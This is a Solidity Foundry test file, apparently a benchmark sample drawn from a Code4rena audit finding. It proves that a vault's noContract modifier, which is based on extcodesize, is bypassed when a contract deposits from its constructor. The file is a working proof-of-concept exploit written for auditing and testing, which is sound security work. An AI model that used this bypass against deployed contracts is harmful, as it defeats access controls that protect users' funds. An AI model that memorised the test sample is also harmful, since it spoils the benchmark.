// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2022-04-jpegd__M9
// Bug: YVault.noContract modifier relies on Address.isContract() (extcodesize), which returns false during a contract's constructor.
// Test: Deploys a non-whitelisted contract that calls YVault.deposit() from its constructor, bypassing noContract and minting vault shares.
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2022-04-jpegd/M9_YVault.sol";

contract MockWantToken {
    string public name = "Want Token";
    string public symbol = "WANT";
    uint8 public decimals = 18;

    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        if (msg.sender != from) {
            allowance[from][msg.sender] -= amount;
        }
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract MockController {
    function balanceOf(address) external pure returns (uint256) {
        return 0;
    }
}

contract ContractDepositor {
    constructor(YVault vault, MockWantToken token, uint256 amount) {
        token.mint(address(this), amount);
        token.approve(address(vault), amount);
        vault.deposit(amount);
    }

    function depositAgain(YVault vault, uint256 amount) external {
        vault.deposit(amount);
    }
}

contract YVaultPocTest is Test {
    MockWantToken token;
    MockController controller;
    YVault vault;

    function setUp() public {
        token = new MockWantToken();
        controller = new MockController();
        vault = new YVault(
            address(token),
            address(controller),
            YVault.Rate({numerator: 1, denominator: 1})
        );
    }

    function test_noContract_constructorBypassesModifier() public {
        uint256 amount = 100e18;
        ContractDepositor depositor = new ContractDepositor(vault, token, amount);
        assertFalse(vault.whitelistedContracts(address(depositor)));
        assertGt(address(depositor).code.length, 0);
        assertEq(vault.balanceOf(address(depositor)), amount);

        // Post-construction call from the same non-whitelisted contract is blocked.
        vm.expectRevert("Contracts not allowed");
        depositor.depositAgain(vault, amount);
    }
}
